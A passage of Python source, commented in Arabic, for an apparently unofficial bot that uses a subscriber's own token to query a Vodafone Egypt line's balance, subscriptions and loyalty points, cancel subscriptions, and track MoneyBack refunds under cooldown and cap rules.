    جلب الرصيد الأساسي (LE)، الرصيد السالب (سلفني/PT)، فليكساوية، دقائق العيلة،
    فليكسات الدورة الجاية، وحد الماني باك من usageConsumptionReport.
    """
    params = {"bucket.product.publicIdentifier": msisdn, "@type": "aggregated"}
    web_headers = build_web_headers(
        msisdn, token, lang="AR", referer="https://web.vodafone.com.eg/spa/flexHome"
    )
    status, data, raw = await async_request(
        "GET", f"{VODAFONE_WEB}/usage/usageConsumptionReport",
        params=params, headers=web_headers, timeout=25,
    )

    # fallback على سيرفر الموبايل لو الويب لم يستجب
    if status != 200 or not isinstance(data, list):
        mob_headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": msisdn,
                "api-host": "usageConsumptionHost",
                "useCase": "aggregated",
                "api-version": "v2",
            },
            fingerprint_msisdn=msisdn,
        )
        status, data, raw = await async_request(
            "GET", f"{VODAFONE_API}/usage/usageConsumptionReport",
            params=params, headers=mob_headers, timeout=25,
        )

    if status != 200 or not isinstance(data, list):
        return {"success": False, "message": f"فشل جلب الرصيد (كود {status})", "raw": raw[:300]}

    balance: Optional[float] = None
    negative_balance: Optional[float] = None
    flexawaya: Optional[float] = None
    next_cycle_quota: Optional[float] = None
    family_mins: Optional[float] = None
    refund_capping: Optional[float] = None
    tariff_id: Optional[str] = None
    buckets_out: List[Dict[str, Any]] = []

    for section in data:
        if not isinstance(section, dict):
            continue
        stype = str(section.get("@type") or "")

        # 1) قسم التعريفة والرصيد الأساسي (LE)
        if stype == "Tariff":
            if section.get("id"):
                tariff_id = str(section["id"])
            for b in section.get("bucket") or []:
                if not isinstance(b, dict):
                    continue
                for bb in b.get("bucketBalance") or []:
                    if not isinstance(bb, dict):
                        continue
                    if bb.get("@type") == "Remaining":
                        rem = bb.get("remainingValue") or {}
                        amt = rem.get("amount") if isinstance(rem, dict) else None
                        if isinstance(amt, (int, float)):
                            balance = float(amt)

        # 2) قسم الباقات والخدمات الإضافية
        elif stype == "OTHERS":
            for b in section.get("bucket") or []:
                if not isinstance(b, dict):
                    continue
                usage_type = str(b.get("usageType") or "").lower()
                products = b.get("product") if isinstance(b.get("product"), list) else []
                prod_ids = {str(p.get("id") or "") for p in products if isinstance(p, dict)}
                prod_names = [str(p.get("name") or "") for p in products if isinstance(p, dict) and p.get("name")]
                display_name = prod_names[0] if prod_names else usage_type

                # نتجاهل LIVE_DL_ITEM لأن قيمته السالبة الضخمة بتبوظ الحسبة
                if "1008" in prod_ids or "LIVE_DL_ITEM" in prod_names:
                    continue

                rem_amt = None
                rem_unit = ""
                for bb in b.get("bucketBalance") or []:
                    if isinstance(bb, dict) and bb.get("@type") == "Remaining":
                        rv = bb.get("remainingValue") or {}
                        if isinstance(rv, dict) and isinstance(rv.get("amount"), (int, float)):
                            rem_amt = float(rv["amount"])
                            rem_unit = str(rv.get("units") or "")
                        break

                if rem_amt is None:
                    continue

                if usage_type == "negativebalance" or "Negative Balance" in prod_ids:
                    negative_balance = round(rem_amt / 100.0, 2) if rem_unit.upper() == "PT" else rem_amt
                elif usage_type == "count" or "Flexawaya" in prod_names:
                    flexawaya = rem_amt
                    buckets_out.append({"name": "فليكساوية", "amount": rem_amt, "unit": "فليكس"})
                elif usage_type == "limit" or "Next_Cycle_Quota" in prod_ids:
                    next_cycle_quota = rem_amt
                    buckets_out.append({"name": "فليكسات الدورة الجاية", "amount": rem_amt, "unit": "فليكس"})
                elif usage_type == "mins" or "Family_Mins" in prod_ids:
                    family_mins = rem_amt
                    buckets_out.append({"name": "دقائق العيلة", "amount": rem_amt, "unit": "دقيقة"})
                elif usage_type == "money" or "Refund Capping" in prod_ids:
                    refund_capping = rem_amt
                elif rem_amt > 0 and usage_type not in ("monetary", "sendcapping"):
                    buckets_out.append({"name": display_name, "amount": rem_amt, "unit": rem_unit})

    return {
        "success": True,
        "balance": balance,
        "negative_balance": negative_balance,
        "flex_remaining": flexawaya,
        "flexawaya": flexawaya,
        "next_cycle_quota": next_cycle_quota,
        "family_mins": family_mins,
        "refund_capping": refund_capping,
        "tariff_id": tariff_id,
        "buckets": buckets_out,
        "raw": data,
    }


async def _safe_family_for_dashboard(token: str, phone: str) -> Dict[str, Any]:
    """استدعاء آمن لبيانات العيلة داخل الداشبورد بدون تعطيل شاشة الدخول."""
    try:
        return await get_family_members(token, phone, silent=True)
    except TypeError:
        try:
            return await get_family_members(token, phone)
        except Exception:
            return {}
    except Exception:
        return {}


async def get_dashboard_data(token: str, phone: str) -> Dict[str, Any]:
    """تجميع كامل بيانات الحساب لشاشة الدخول (الاسم، الـ ID، النظام الحقيقي، الرصيد، الباقة، الصلاحية، النقاط)."""
    jwt_info = extract_jwt_userinfo(token)
    service_code = jwt_info.get("service_class_code") or ""

    result: Dict[str, Any] = {
        "success": False,
        "name": jwt_info.get("full_name") or "صديقي",
        "customer_id": jwt_info.get("customer_id") or "—",
        "contract_id": jwt_info.get("contract_id") or "—",
        "account_number": jwt_info.get("account_number") or "—",
        "contract_status": jwt_info.get("contract_status") or "",
        "customer_type": jwt_info.get("customer_type") or "",
        "system": translate_system(extract_tariff_from_jwt(token)),
        "package_price": None,
        "total_flex": None,
        "owner_flex": None,
        "balance": None,
        "negative_balance": None,
        "flex": None,
        "flexawaya": None,
        "next_cycle_quota": None,
        "family_mins": None,
        "loyalty_points": None,
        "loyalty_egp": None,
        "renewal": "غير متاح",
        "validity_from": "",
        "days_left": None,
        "family_active": 0,
        "family_pending": 0,
        "family_max": 0,
        "is_owner": jwt_info.get("is_owner", False),
    }

    bal, info, loyalty, offering, fam, subs = await asyncio.gather(
        get_balance_flex(token, phone),
        get_line_info(token, phone),
        get_loyalty_points(token, phone),
        get_product_offering_details(token, phone, service_code),
        _safe_family_for_dashboard(token, phone),
        get_subscriptions(token, phone),
        return_exceptions=True,
    )

    # 1) الرصيد والباقات الإضافية
    if isinstance(bal, dict) and bal.get("success"):
        result["success"] = True
        result["balance"] = bal.get("balance")
        result["negative_balance"] = bal.get("negative_balance")
        result["flexawaya"] = bal.get("flexawaya")
        result["next_cycle_quota"] = bal.get("next_cycle_quota")
        result["family_mins"] = bal.get("family_mins")
        result["flex"] = bal.get("flex_remaining")
        if not service_code and bal.get("tariff_id"):
            service_code = str(bal["tariff_id"])
            if not (isinstance(offering, dict) and offering.get("success")):
                offering = await get_product_offering_details(token, phone, service_code)

    # 2) البروفايل والـ IDs
    if isinstance(info, dict) and info.get("success"):
        if info.get("full_name"):
            result["name"] = info["full_name"]
        if info.get("customer_id"):
            result["customer_id"] = info["customer_id"]
        if info.get("contract_id"):
            result["contract_id"] = info["contract_id"]
        if info.get("account_number"):
            result["account_number"] = info["account_number"]

    # 3) اسم النظام الحقيقي وتفاصيل الباقة من الكتالوج
    if isinstance(offering, dict) and offering.get("success"):
        if offering.get("name"):
            result["system"] = translate_system(offering["name"])
        result["package_price"] = offering.get("price")
        if offering.get("flex_quota"):
            result["total_flex"] = offering["flex_quota"]

    # 4) صلاحية الباقة (باقي كام يوم) + حصص الفليكس من العيلة
    if isinstance(fam, dict):
        if fam.get("validity_to"):
            result["renewal"] = fam["validity_to"]
            result["validity_from"] = fam.get("validity_from", "")
            result["days_left"] = fam.get("days_left")
        if fam.get("total_flex"):
            result["total_flex"] = fam["total_flex"]
        if fam.get("owner_flex") is not None:
            result["owner_flex"] = fam["owner_flex"]
            result["flex"] = fam["owner_flex"]
        result["family_active"] = fam.get("active_count", len(fam.get("active") or []))
        result["family_pending"] = fam.get("pending_count", len(fam.get("pending") or []))
        result["family_max"] = fam.get("max_members", 0)

    # 5) نقاط فودافون
    if isinstance(loyalty, dict) and loyalty.get("success"):
        result["loyalty_points"] = loyalty.get("points")
        result["loyalty_egp"] = loyalty.get("amount_egp")

    # 6) بديل لتاريخ التجديد لو الخط مش على فليكس فاميلي
    if result["renewal"] == "غير متاح" and isinstance(subs, tuple) and subs[0] and isinstance(subs[1], (dict, list)):
        renewal = _extract_renewal_date(subs[1])
        if renewal:
            result["renewal"] = renewal
            try:
                end_dt = datetime.strptime(renewal[:10], "%Y-%m-%d").date()
                result["days_left"] = (end_dt - now_cairo().date()).days
            except Exception:
                pass

    return result


def _extract_renewal_date(data: Any) -> Optional[str]:
    """استخراج تاريخ انتهاء/تجديد الباقة من رد الاشتراكات."""
    found: List[str] = []

    def walk(obj: Any) -> None:
        if isinstance(obj, dict):
            for k, v in obj.items():
                kl = k.lower()
                if kl in ("renewaldate", "nextrenewaldate", "effectiveto", "enddate", "todate"):
                    if isinstance(v, str) and re.search(r"\d{4}-\d{2}-\d{2}", v):
                        found.append(v)
                    elif isinstance(v, dict) and isinstance(v.get("date"), str):
                        found.append(v["date"])
                elif kl == "validfor" and isinstance(v, dict):
                    end_dt = v.get("endDateTime") or v.get("endDate")
                    if isinstance(end_dt, str) and re.search(r"\d{4}-\d{2}-\d{2}", end_dt):
                        found.append(end_dt)
                walk(v)
        elif isinstance(obj, list):
            for it in obj:
                walk(it)

    walk(data)
    if not found:
        return None
    today_str = now_cairo().strftime("%Y-%m-%d")
    future = [d[:10] for d in found if d[:10] >= today_str]
    best = min(future) if future else max(d[:10] for d in found)
    return best


# ==============================================================================
#  4.2  الاشتراكات (عرض / إلغاء)
# ==============================================================================
async def get_subscriptions(token: str, number: str) -> Tuple[bool, Any]:
    """جلب كل اشتراكات الخط بنفس عقد فودافون الحقيقي (SubscriptionManagement + UponRecharge)."""
    url = (
        f"{VODAFONE_API}/pim/product?relatedParty.id={number}"
        f"&@type=AllInOne&relatedParty.name=SubscriptionManagement"
        f"&$.specification.characteristicValue.UponRecharge=true"
    )
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": number,
            "api-host": "ProductInventoryManagementHost",
            "useCase": "AllInOne",
            "api-version": "v2",
        },
        fingerprint_msisdn=number,
    )
    status, data, raw = await async_request("GET", url, headers=headers, timeout=25)
    if status == 200:
        return True, data
    return False, f"فشل جلب الاشتراكات (كود {status})"


def _subscription_name(p: Dict[str, Any], po: Dict[str, Any], pid: str) -> str:
    """اسم الباقة المقروء من كل أماكن فودافون؛ والاحتياطي هو المعرّف الحقيقي مش نص مخترع."""
    product = p.get("product") if isinstance(p.get("product"), dict) else {}
    prices = p.get("productPrice") if isinstance(p.get("productPrice"), list) else []
    # الأسماء الحقيقية في الريكوستات أحيانًا داخل productPrice.description
    for price in prices:
        if isinstance(price, dict) and price.get("description"):
            return str(price["description"]).strip()

    named = (
        p.get("name")
        or po.get("name")
        or product.get("name")
        or p.get("description")
        or product.get("description")
    )
    if named:
        return str(named).strip()

    # بعض الباقات مالهاش name، لكن اسمها موجود كـ characteristic.
    for ch in p.get("characteristic") or []:
        if not isinstance(ch, dict):
            continue
        cname = str(ch.get("name") or "")
        if cname in ("Name_Assignment", "name", "Name", "PackageName", "ProductName") and ch.get("value"):
            return str(ch["value"]).strip()

    if pid:
        # استخدم المعرّف الحقيقي زي ما جا من فودافون، بدون تعديل حروف أو اختراع اسم.
        return pid
    return "باقة"


def parse_subscriptions(data: Any) -> List[Dict[str, Any]]:
    """تحويل الاشتراكات لباقة واحدة لكل اشتراك، مع id + encProductId للإلغاء الآمن."""
    items: List[Dict[str, Any]] = []
    seen = set()
    if isinstance(data, dict):
        candidates = data.get("product") or data.get("items") or data.get("productOrderItem") or []
    elif isinstance(data, list):
        candidates = data
    else:
        candidates = []

    for p in candidates if isinstance(candidates, list) else []:
        if not isinstance(p, dict):
            continue
        po = p.get("productOffering") if isinstance(p.get("productOffering"), dict) else {}
        product = p.get("product") if isinstance(p.get("product"), dict) else {}
        pid = str(p.get("id") or po.get("id") or product.get("id") or "").strip()
        enc = str(
            product.get("encProductId")
            or po.get("encProductId")
            or p.get("encProductId")
            or po.get("encProductID")
            or p.get("encProductID")
            or ""
        ).strip()
        name = _subscription_name(p, po, pid)
        status = str(p.get("status") or p.get("state") or "active")
        dedupe_key = pid or enc or name
        if not (pid or name or enc):
            continue
        if dedupe_key in seen:
            continue
        seen.add(dedupe_key)
        items.append(
            {
                "id": pid,
                "name": name,
                "status": status,
                "enc_product_id": enc,
                "is_bundle": bool(p.get("isBundle")),
                "is_customer_visible": p.get("isCustomerVisible"),
                "type": str(p.get("@type") or ""),
                "raw": p,
            }
        )
    return items


async def cancel_subscription(
    token: str,
    number: str,
    product_id: str,
    *,
    enc_product_id: str = "",
    drop_addons: Optional[bool] = None,
) -> Tuple[bool, str]:
    """
    إلغاء اشتراك معيّن بنفس عقد فودافون:
    POST /pom/productOrder + DataLineAddons + AllInOneOffer + delete + encProductId.
    DropAddons لا يتم إرساله أبدًا إلا صراحةً، ولا يتم اختراعه من عندنا.
    """
    url = f"{VODAFONE_API}/pom/productOrder"
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": number,
            "api-host": "ProductOrderingManagement",
            "useCase": "DataLineAddons",
            "api-version": "v2",
        },
        fingerprint_msisdn=number,
    )
    characteristics: List[Dict[str, Any]] = [
        {"name": "LangId", "value": "en"},
        {"name": "ExecutionType", "value": "Sync"},
    ]
    if drop_addons is not None:
        characteristics.append({"name": "DropAddons", "value": bool(drop_addons)})
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "delete",
                "id": product_id,
                "product": {
                    "characteristic": characteristics,
                    "encProductId": enc_product_id,
                    "id": product_id,
                    "relatedParty": [{"id": number, "name": "MSISDN", "role": "Subscriber"}],
                },
            }
        ],
        "@type": "AllInOneOffer",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202, 204):
        return True, "✅ تم إرسال طلب إلغاء الاشتراك بنجاح."
    msg = ""
    if isinstance(data, dict):
        msg = str(data.get("reason") or data.get("message") or data.get("code") or "")
    return False, f"❌ فشل الإلغاء (كود {status}) {msg[:150]}"


# ==============================================================================
#  4.3  الرصيد المستحق / المديونية
# ==============================================================================
async def get_due_balance(token: str, msisdn: str) -> Dict[str, Any]:
    """جلب الرصيد المستحق (المديونية/سلفني) مع قراءة مباشرة من Negative Balance."""
    bal = await get_balance_flex(token, msisdn)
    if bal.get("success"):
        neg = bal.get("negative_balance")
        due = abs(float(neg)) if isinstance(neg, (int, float)) and neg < 0 else 0.0
        # نجاح usageConsumptionReport بدون Negative Balance يعني مفيش مديونية، مش 404.
        return {
            "success": True,
            "due": due,
            "credit": bal.get("balance"),
            "negative_balance": neg,
            "raw": bal.get("raw"),
        }

    url = f"{VODAFONE_API}/pbm/prepayBalanceManagement/v4/balance"
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": msisdn, "api-version": "v4"},
        fingerprint_msisdn=msisdn,
    )
    status, data, raw = await async_request("GET", url, headers=headers, timeout=25)
    if status == 200 and isinstance(data, (dict, list)):
        due = None
        credit = None

        def walk(obj: Any) -> None:
            nonlocal due, credit
            if isinstance(obj, dict):
                for k, v in obj.items():
                    if "due" in k.lower() and isinstance(v, (int, float)):
                        due = float(v)
                    if "credit" in k.lower() and isinstance(v, (int, float)):
                        credit = float(v)
                    walk(v)
            elif isinstance(obj, list):
                for it in obj:
                    walk(it)

        walk(data)
        return {"success": True, "due": due, "credit": credit, "raw": data}
    return {"success": False, "message": f"تعذر جلب الرصيد المستحق (كود {status})"}


# ==============================================================================
#  4.4  MoneyBack (استعلام + استرجاع + حجز استرجاع باقة)
# ==============================================================================
# العقد الحقيقي من كابتشر فودافون (ريكوستات الماني باك):
#   GET  /usagemng/usage?@type=BalanceDetails  -> حركة الرصيد و RefundableFlag
#   POST /pom/productOrder  useCase=MONEYBACK  -> {"state":"Completed"}
# ملاحظة مهمة: فودافون مش بترجّع "request id" ولا "source" لكل حركة،
# فالبوت بيولّد رقم طلب محلي ثابت من EncProductID، ويسجّل المصدر اللي شاف
# الحركة فيه (App / Web / App + Web) بدل اختراع بيانات من عنده.
MB_STATUS_PENDING = "PENDING"
MB_STATUS_UNDER_REVIEW = "UNDER_REVIEW"
MB_STATUS_ELIGIBLE = "ELIGIBLE"
MB_STATUS_REFUNDED = "REFUNDED"
MB_STATUS_REJECTED = "REJECTED"
MB_STATUS_CANCELLED = "CANCELLED"
MB_STATUS_SCHEDULED = "SCHEDULED"
MB_STATUS_NOT_ELIGIBLE = "NOT_ELIGIBLE"  # حالة إضافية: فودافون راجعة RefundableFlag=N

MB_STATUS_LABELS = {
    MB_STATUS_PENDING: "⏳ قيد الانتظار",
    MB_STATUS_UNDER_REVIEW: "🔎 تحت المراجعة",
    MB_STATUS_ELIGIBLE: "✅ مؤهل للاسترجاع",
    MB_STATUS_REFUNDED: "💸 تم الاسترجاع",
    MB_STATUS_REJECTED: "⛔ مرفوض",
    MB_STATUS_CANCELLED: "❌ ملغي",
    MB_STATUS_SCHEDULED: "📅 محجوز للاسترجاع",
    MB_STATUS_NOT_ELIGIBLE: "🚫 غير مؤهل",
}

MB_BOOKING_STATUS_LABELS = {
    "SCHEDULED": "📅 محجوز",
    "EXECUTING": "⚙️ جاري التنفيذ",
    "EXECUTED": "💸 تم التنفيذ",
    "FAILED": "⚠️ فشل التنفيذ",
    "CANCELLED": "❌ ملغي",
}

# الـ State Machine: كل انتقال مسموح ومعرّف في مكان واحد.
# الأحداث: review / detect_refundable / detect_not_refundable / schedule /
#          unschedule / execute / reject / cancel
MB_TRANSITIONS: Dict[str, Dict[str, str]] = {
    MB_STATUS_PENDING: {
        "review": MB_STATUS_UNDER_REVIEW,
        "detect_refundable": MB_STATUS_ELIGIBLE,
        "detect_not_refundable": MB_STATUS_NOT_ELIGIBLE,
        "reject": MB_STATUS_REJECTED,
        "cancel": MB_STATUS_CANCELLED,
    },
    MB_STATUS_UNDER_REVIEW: {
        "detect_refundable": MB_STATUS_ELIGIBLE,
        "detect_not_refundable": MB_STATUS_NOT_ELIGIBLE,
        "reject": MB_STATUS_REJECTED,
        "cancel": MB_STATUS_CANCELLED,
    },
    MB_STATUS_ELIGIBLE: {
        "schedule": MB_STATUS_SCHEDULED,
        "execute": MB_STATUS_REFUNDED,
        "detect_not_refundable": MB_STATUS_NOT_ELIGIBLE,
        "reject": MB_STATUS_REJECTED,
        "cancel": MB_STATUS_CANCELLED,
    },
    MB_STATUS_NOT_ELIGIBLE: {
        "detect_refundable": MB_STATUS_ELIGIBLE,
    },
    MB_STATUS_SCHEDULED: {
        "execute": MB_STATUS_REFUNDED,
        "unschedule": MB_STATUS_ELIGIBLE,
        "reject": MB_STATUS_REJECTED,
        "cancel": MB_STATUS_CANCELLED,
    },
    MB_STATUS_REFUNDED: {},
    MB_STATUS_REJECTED: {},
    MB_STATUS_CANCELLED: {},
}

MB_TERMINAL_STATUSES = {MB_STATUS_REFUNDED, MB_STATUS_CANCELLED, MB_STATUS_REJECTED}
MB_SLOT_HOURS = (12, 15, 18, 21)
MB_SLOT_DAYS = 3


def mb_transition(current: str, event: str) -> str:
    """ينفّذ انتقال حالة أو يرفع ValueError لو الانتقال غير مسموح."""
    allowed = MB_TRANSITIONS.get(current)
    if not allowed or event not in allowed:
        raise ValueError(f"invalid MoneyBack transition: {current} --{event}-->")
    return allowed[event]


def mb_can_transition(current: str, new_status: str) -> bool:
    return new_status in set(MB_TRANSITIONS.get(current, {}).values())


def mb_status_label(status: str) -> str:
    return MB_STATUS_LABELS.get(status, status or "—")


def mb_request_key(
    msisdn: str,
    enc_product_id: str = "",
    event_date: str = "",
    description: str = "",
    amount: Any = None,
) -> str:
    """
    رقم طلب محلي ثابت. فودافون مش بترجّع ID للحركة، فبنبني بصمة من
    EncProductID (الأولوية) أو التاريخ/الوصف/المبلغ، ونعرضها كـ MB-XXXXXXXX.
    """
    seed = str(enc_product_id or "").strip()
    if not seed:
        seed = f"{event_date}|{description}|{amount if amount is not None else ''}"
    digest = hashlib.sha256(f"VF_MB|{msisdn}|{seed}".encode("utf-8")).hexdigest()
    return f"MB-{digest[:8].upper()}"


def _mb_as_amount(value: Any) -> Optional[float]:
    try:
        return float(value)
    except (TypeError, ValueError):
        return None


def _mb_digits(value: Any) -> str:
    return re.sub(r"\D", "", str(value or ""))


def _mb_same_msisdn(left: Any, right: Any) -> bool:
    a, b = _mb_digits(left), _mb_digits(right)
    return bool(a and b and a == b)


def _mb_when_text(value: Any) -> str:
    return str(value or "").replace("T", " ")[:16]


# ------------------------- قفل الـ30 يوم وحد الاسترجاع -------------------------
# فودافون بتسمح باسترجاع واحد كل 30 يوم، وبحد أقصى 600 ج.م في الفترة،
# والاسترجاع مسموح فقط خلال 7 أيام من تاريخ العملية (نفس آلية بوت MoneyBack).
# آخر استرجاع بيتعرف من حركة الرصيد نفسها: Adjustment موجب واسمها فيه REFUND
# (مثال حقيقي من الريكوستات: C-SHARK-REN-REFUND / C-VFPLUS-COMBO-120LE-REFUND).
MB_REFUND_COOLDOWN_DAYS = int(os.getenv("MONEYBACK_COOLDOWN_DAYS", "30") or 30)
MB_REFUND_WINDOW_DAYS = int(os.getenv("MONEYBACK_WINDOW_DAYS", "7") or 7)
MB_REFUND_CAP_EGP = float(os.getenv("MONEYBACK_CAP_EGP", "600") or 600)
MB_REFUND_MARKERS = (
    "REFUND",
    "MONEYBACK",
    "MONEY BACK",
    "SELFREFUND",
    "استرداد",
    "استرجاع",
    "رد المبلغ",
)
MB_PACKAGE_WORDS = ("باقة", "فليكس", "باكدج", "BUNDLE", "FLEX", "COMBO", "PACKAGE")
MB_TRANSFER_WORDS = ("تحويل", "TRANSFER")


def mb_format_12h_ar(value: Any) -> str:
    """نفس صيغة بوت MoneyBack: 2026-12-05 الساعة 10:24 PM (22:24)."""
    dt = value if isinstance(value, datetime) else _mb_parse_dt(value)
    if not dt:
        return "—"
    period = "AM" if dt.hour < 12 else "PM"
    return (
        f"{dt.strftime('%Y-%m-%d')} الساعة "
        f"{dt.strftime('%I:%M').lstrip('0') or '12:00'} {period} "
        f"({dt.strftime('%H:%M')})"
    )


def mb_window_deadline(event_date: Any) -> Optional[datetime]:
    """آخر لحظة مسموح فيها استرجاع الباقة = تاريخ العملية + 7 أيام."""
    at = _mb_parse_dt(event_date)
    return at + timedelta(days=MB_REFUND_WINDOW_DAYS) if at else None


def mb_within_window(event_date: Any, now: Optional[datetime] = None) -> bool:
    deadline = mb_window_deadline(event_date)
    if not deadline:
        return False
    return (now or now_cairo()) <= deadline


def mb_eta_slot_key(next_at: Optional[datetime]) -> str:
    """موعد حجز تلقائي آمن بعد انتهاء قفل الـ30 يوم بـ6 دقايق (أكبر من حد الـ5 دقايق)."""
    if not next_at:
        return ""
    return (next_at + timedelta(minutes=6)).strftime("%Y%m%d-%H%M")


def _mb_parse_dt(value: Any) -> Optional[datetime]:
    text = str(value or "").strip().replace("T", " ")[:19]
    for fmt in ("%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M"):
        try:
            return datetime.strptime(text, fmt)
        except ValueError:
            continue
    return None


def mb_is_refund_entry(item: Dict[str, Any]) -> bool:
    """
    هل العنصر ده استرجاع فعلي (مش شراء ولا استهلاك)؟
    نفس آلية بوت MoneyBack: Adjustment موجب + (اسم/وصف فيه REFUND أو وصف عربي
    للاسترداد) أو (Adjustment موجب + وصف باقة/فليكس/تحويل).
    """
    if not isinstance(item, dict):
        return False
    amount = item.get("signed_amount")
    if not isinstance(amount, (int, float)) or amount <= 0:
        return False
    if str(item.get("type") or "").strip().lower() != "adjustment":
        return False
    name = str(item.get("name_char") or "").upper()
    desc_raw = str(item.get("description") or "")
    desc = desc_raw.upper()
    if any(marker in name or marker in desc for marker in MB_REFUND_MARKERS):
        return True
    return any(word in desc for word in MB_PACKAGE_WORDS + MB_TRANSFER_WORDS)


def mb_refund_key(msisdn: str, refunded_at: str, amount: Any, description: str) -> str:
    digest = hashlib.sha256(
        f"VF_MB_RF|{msisdn}|{refunded_at}|{amount}|{description}".encode("utf-8")
    ).hexdigest()
    return f"RF-{digest[:10].upper()}"


def mb_upsert_refund(
    user_id: int,
    msisdn: str,
    item: Dict[str, Any],
    source: str = "",
) -> Optional[Dict[str, Any]]:
    """يحفظ استرجاع حقيقي في السجل المحلي (idempotent بالمفتاح)."""
    if not mb_is_refund_entry(item):
        return None
    refunded_at = str(item.get("event_date") or "").strip().replace("T", " ")
    if not refunded_at:
        return None
    amount = abs(float(item.get("signed_amount") or 0))
    description = str(item.get("description") or "استرجاع").strip()
    name_char = str(item.get("name_char") or "")
    key = mb_refund_key(msisdn, refunded_at, amount, description)
    now_iso = now_cairo().isoformat(timespec="seconds")

    # منع العدّ المزدوج: البوت بيسجّل الاسترجاع لحظة نجاحه، وبعدها فودافون
    # بتنزّله في الـ ledger بنفس المبلغ. لازم يتحسب استرجاع واحد مش اتنين
    # (وإلا حد الـ600 وقفل الـ30 يوم هيتحسبوا غلط).
    with _DBSession() as conn:
        same_amount = conn.execute(
            "SELECT * FROM moneyback_refund_history "
            "WHERE user_id = ? AND ABS(COALESCE(amount, 0) - ?) < 0.01",
            (user_id, amount),
        ).fetchall()
        at = _mb_parse_dt(refunded_at)
        for row in same_amount:
            row = dict(row)
            if msisdn and not _mb_same_msisdn(row.get("msisdn"), msisdn):
                continue
            other_at = _mb_parse_dt(row.get("refunded_at"))
            if not at or not other_at:
                continue
            gap = abs((at - other_at).total_seconds())
            is_bot_row = str(row.get("name_char") or "").upper() == "BOT-SELFREFUND"
            if name_char.upper() == "BOT-SELFREFUND" and not is_bot_row and gap <= 86400:
                # فودافون سجلت الاسترجاع قبل كده — نستخدم سطرها هي مش سطرنا.
                return {
                    "refund_key": row.get("refund_key"),
                    "amount": row.get("amount"),
                    "description": row.get("description"),
                    "refunded_at": row.get("refunded_at"),
                    "source": row.get("source"),
                }
            if name_char.upper() != "BOT-SELFREFUND" and is_bot_row and gap <= 172800:
                # سطر البوت المؤقت اتأكد من فودافون — نشيله عشان ميتحسبش مرتين.
                conn.execute(
                    "DELETE FROM moneyback_refund_history WHERE user_id = ? AND refund_key = ?",
                    (user_id, row.get("refund_key")),
                )

        conn.execute(
            "INSERT OR IGNORE INTO moneyback_refund_history "
            "(user_id, refund_key, msisdn, description, amount, refunded_at, name_char, source, created_at) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)",
            (
                user_id,
                key,
                msisdn,
                description[:180],
                amount,
                refunded_at,
                str(item.get("name_char") or "")[:120],
                source,
                now_iso,
            ),
        )
    return {
        "refund_key": key,
        "amount": amount,
        "description": description,
        "refunded_at": refunded_at,
        "source": source,
    }


def mb_list_refunds(user_id: int, msisdn: str = "", days: Optional[int] = None) -> List[Dict[str, Any]]:
    query = "SELECT * FROM moneyback_refund_history WHERE user_id = ?"
    args: List[Any] = [user_id]
    if days is not None:
        since = (now_cairo() - timedelta(days=max(1, int(days)))).isoformat(timespec="seconds")
        query += " AND refunded_at >= ?"
        args.append(since.replace("T", " ")[:19])
    query += " ORDER BY refunded_at DESC"
    with _DBSession() as conn:
        rows = conn.execute(query, args).fetchall()
    result = [dict(r) for r in rows]
    if msisdn:
        result = [r for r in result if _mb_same_msisdn(r.get("msisdn"), msisdn)]
    return result


def mb_last_refund(user_id: int, msisdn: str = "") -> Optional[Dict[str, Any]]:
    refunds = mb_list_refunds(user_id, msisdn)
    return refunds[0] if refunds else None


def mb_human_remaining(delta: timedelta) -> str:
    """نص عربي دقيق: أيام/ساعات/دقائق."""
    total_seconds = max(0, int(delta.total_seconds()))
    days, rem = divmod(total_seconds, 86400)
    hours, rem = divmod(rem, 3600)
    minutes = rem // 60
    parts: List[str] = []
    if days:
        parts.append(f"{days} يوم")
    if hours:
        parts.append(f"{hours} ساعة")
    if minutes or not parts:
        parts.append(f"{minutes} دقيقة")
    return " و ".join(parts)


def mb_refund_state(
    user_id: int,
    msisdn: str = "",
    cap_available: Optional[float] = None,
) -> Dict[str, Any]:
    """
    حالة قفل الـ30 يوم + حد الاسترجاع للخط الحالي.
    بيرجّع آخر استرجاع، الموعد اللي هيبقى فيه مؤهل، والباقي بالدقيقة.
    """
    now = now_cairo()
    last = mb_list_refunds(user_id, msisdn, days=MB_REFUND_COOLDOWN_DAYS)
    last_refund = last[0] if last else None
    active = False
    next_at: Optional[datetime] = None
    remaining_text = ""

    if last_refund:
        last_at = _mb_parse_dt(last_refund.get("refunded_at"))
        if last_at:
            next_at = last_at + timedelta(days=MB_REFUND_COOLDOWN_DAYS)
            active = now < next_at
            if active:
                remaining_text = mb_human_remaining(next_at - now)

    used_in_window = round(sum(float(r.get("amount") or 0) for r in last), 2)
    available = cap_available
    if available is None and used_in_window:
        available = round(max(0.0, MB_REFUND_CAP_EGP - used_in_window), 2)
    if available is None:
        available = MB_REFUND_CAP_EGP

    return {
        "active": active,
        "last_refund": last_refund,
        "last_at": last_refund.get("refunded_at") if last_refund else "",
        "next_at": next_at,
        "next_at_text": next_at.strftime("%Y-%m-%d %H:%M") if next_at else "",
        "remaining_text": remaining_text,
        "seconds_left": max(0, int((next_at - now).total_seconds())) if active and next_at else 0,
        "cap_total": MB_REFUND_CAP_EGP,
        "cap_used": used_in_window,
        "cap_available": round(float(available), 2),
        "refund_count": len(last),
    }


def mb_refund_state_text(state: Dict[str, Any]) -> str:
    """نص منظم ومختصر لحالة القفل وحد الاسترجاع، بدون أي نجوم أو Bold."""
    lines: List[str] = []
    if state.get("active"):
        last = state.get("last_refund") or {}
        lines.append("❌ غير مسموح لك ماني باك حاليًا")
        lines.append("━━━━━━━━━━━━━━━━━━")
        lines.append("📅 آخر استرجاع:")
        lines.append(f"   {mb_format_12h_ar(state.get('last_at'))}")
        if last:
            lines.append(
                f"🏷️ الباقة: {str(last.get('description') or 'استرجاع')[:60]} — "
                f"{fmt_money(last.get('amount'))} ج.م"
            )
        lines.append("")
        lines.append("⏳ متاح بعد:")
